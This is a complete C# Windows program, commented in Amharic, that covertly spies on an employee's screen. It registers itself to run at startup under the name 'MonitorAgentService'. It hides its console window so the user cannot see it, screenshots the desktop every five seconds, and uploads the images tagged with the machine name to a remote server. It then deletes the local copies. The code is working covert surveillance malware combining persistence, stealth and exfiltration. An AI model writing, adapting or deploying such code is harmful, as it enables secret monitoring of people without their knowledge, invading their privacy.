using System;
using System.Drawing;
using System.Drawing.Imaging;
using System.IO;
using System.Net.Http;
using System.Threading;
using System.Threading.Tasks;
using System.Windows.Forms;
using Microsoft.Win32;

namespace ConsoleApp1
{
    internal class Program
    {
        // ፎቶዎቹ በሰራተኛው ፒሲ ላይ ለጊዜው የሚቀመጡበት ድብቅ ማህደር
        private static string localFolder = @"C:\Windows\Temp\DskLogs";

        // 💡 ማሻሻያ፦ የእርስዎ ትክክለኛ የሬንደር ኦንላይን መገናኛ ሊንክ ከነ /upload መጨረሻው እዚህ ገብቷል
        private static string serverUrl = "https://onrender.com";

        static async Task Main(string[] args)
        {
            // 1. ኮምፒውተሩ ሲከፈት አፑ በራሱ ጊዜ እንዲነሳ ማድረግ (Startup Registry)
            AddToStartup();

            if (!Directory.Exists(localFolder))
            {
                Directory.CreateDirectory(localFolder);
            }

            // 2. የኮንሶል ጥቁሩ ሳጥን እንዳይታይ ሙሉ በሙሉ በድብቅ (Hidden Background Mode) ማስኬድ
            HideConsoleWindow();

            while (true)
            {
                try
                {
                    // የኮምፒውተሩን/የሰራተኛውን እውነተኛ ስም መለየት
                    string pcName = Environment.MachineName;
                    string timestamp = DateTime.Now.ToString("yyyyMMdd_HHmmss");
                    string filePath = Path.Combine(localFolder, $"{pcName}_{timestamp}.jpg");

                    // ሀ. ስክሪንሻት ማንሳት
                    CaptureDesktop(filePath);

                    // ለ. ከ 24 ሰዓት (1 ቀን) በላይ የቆዩ የቆዩ ሎካል ፋይሎችን ማጽዳት
                    CleanOldLocalFiles();

                    // ሐ. ኢንተርኔት ካለ አዲሱንም ሆነ የቆዩ ኦፍላይን ፋይሎችን ወደ ሬንደር መላክ
                    if (System.Net.NetworkInformation.NetworkInterface.GetIsNetworkAvailable() && File.Exists(filePath))
                    {
                        await SyncOfflineFiles(pcName);
                        await UploadFile(filePath, pcName);
                    }
                }
                catch { }

                // በየ 5 ሰከንዱ (5000 ሚሊሰከንድ) እንዲደገም ማድረግ
                Thread.Sleep(5000);
            }
        }

        // የስክሪን ፎቶ መቅረጫ ፈንክሽን
        private static void CaptureDesktop(string filename)
        {
            try
            {
                Rectangle bounds = Screen.PrimaryScreen.Bounds;
                using (Bitmap bitmap = new Bitmap(bounds.Width, bounds.Height))
                {
                    using (Graphics g = Graphics.FromImage(bitmap))
                    {
                        g.CopyFromScreen(Point.Empty, Point.Empty, bounds.Size);
                    }
                    bitmap.Save(filename, ImageFormat.Jpeg);
                }
            }
            catch { }
        }

        // ፋይሉን በኦንላይን ወደ ሬንደር ሰርቨር መላኪያ ፈንክሽን
        private static async Task UploadFile(string filePath, string pcName)
        {
            using (var client = new HttpClient())
            {
                // የኮምፒውተሩን ስም ከ HTTP Header ጋር አብሮ ማያያዝ
                client.DefaultRequestHeaders.Add("x-pc-name", pcName);
                using (var content = new MultipartFormDataContent())
                {
                    try
                    {
                        using (var fileStream = new FileStream(filePath, FileMode.Open, FileAccess.Read))
                        {
                            var streamContent = new StreamContent(fileStream);
                            content.Add(streamContent, "file", Path.GetFileName(filePath));

                            var response = await client.PostAsync(serverUrl, content);
                            if (response.IsSuccessStatusCode)
                            {
                                fileStream.Close();
                                // ሰርቨሩ ላይ በተሳካ ሁኔታ ሲያርፍ የሰራተኛውን ፒሲ ማህደሩን ማፅዳት
                                if (File.Exists(filePath)) { File.Delete(filePath); }
                            }
                        }
                    }
                    catch { }
                }
            }
        }

        // ኦፍላይን ተከማችተው የነበሩ የቆዩ ፋይሎችን ኔትወርክ ሲመጣ በድጋሚ መላኪያ
        private static async Task SyncOfflineFiles(string pcName)
        {
            if (!Directory.Exists(localFolder)) return;
            string[] files = Directory.GetFiles(localFolder, "*.jpg");
            foreach (string file in files)
            {
                if (File.Exists(file))
                {
                    await UploadFile(file, pcName);
                }
            }
        }

        // ከ 1 ቀን (24 ሰዓት) በላይ የቆዩ የሎካል ፎቶዎችን ማጥፊያ ኮድ
        private static void CleanOldLocalFiles()
        {
            try
            {
                if (!Directory.Exists(localFolder)) return;
                string[] files = Directory.GetFiles(localFolder, "*.jpg");
                foreach (string file in files)
                {
                    FileInfo fi = new FileInfo(file);
                    if (fi.CreationTime < DateTime.Now.AddDays(-1))
                    {
                        fi.Delete();
                    }
                }
            }
            catch { }
        }

        // ዊንዶውስ ሲነሳ አፑ ራሱ እንዲጀምር ማሰሪያ (Windows Registry Startup)
        private static void AddToStartup()
        {
            try
            {
                string appName = "MonitorAgentService";
                string exePath = Application.ExecutablePath;
                using (RegistryKey key = Registry.CurrentUser.OpenSubKey(@"SOFTWARE\Microsoft\Windows\CurrentVersion\Run", true))
                {
                    key.SetValue(appName, "\"" + exePath + "\"");
                }
            }
            catch { }
        }

        // ጥቁሩ የኮንሶል መስኮት ከሰራተኛው እንዳይታይ መደበቂያ (Background Stealth Mode)
        private static void HideConsoleWindow()
        {
            try
            {
                IntPtr handle = GetConsoleWindow();
                if (handle != IntPtr.Zero)
                {
                    ShowWindow(handle, SW_HIDE);
                }
            }
            catch { }
        }

        [System.Runtime.InteropServices.DllImport("kernel32.dll")]
        private static extern IntPtr GetConsoleWindow();

        [System.Runtime.InteropServices.DllImport("user32.dll")]
        private static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);

        private const int SW_HIDE = 0;
    }
}
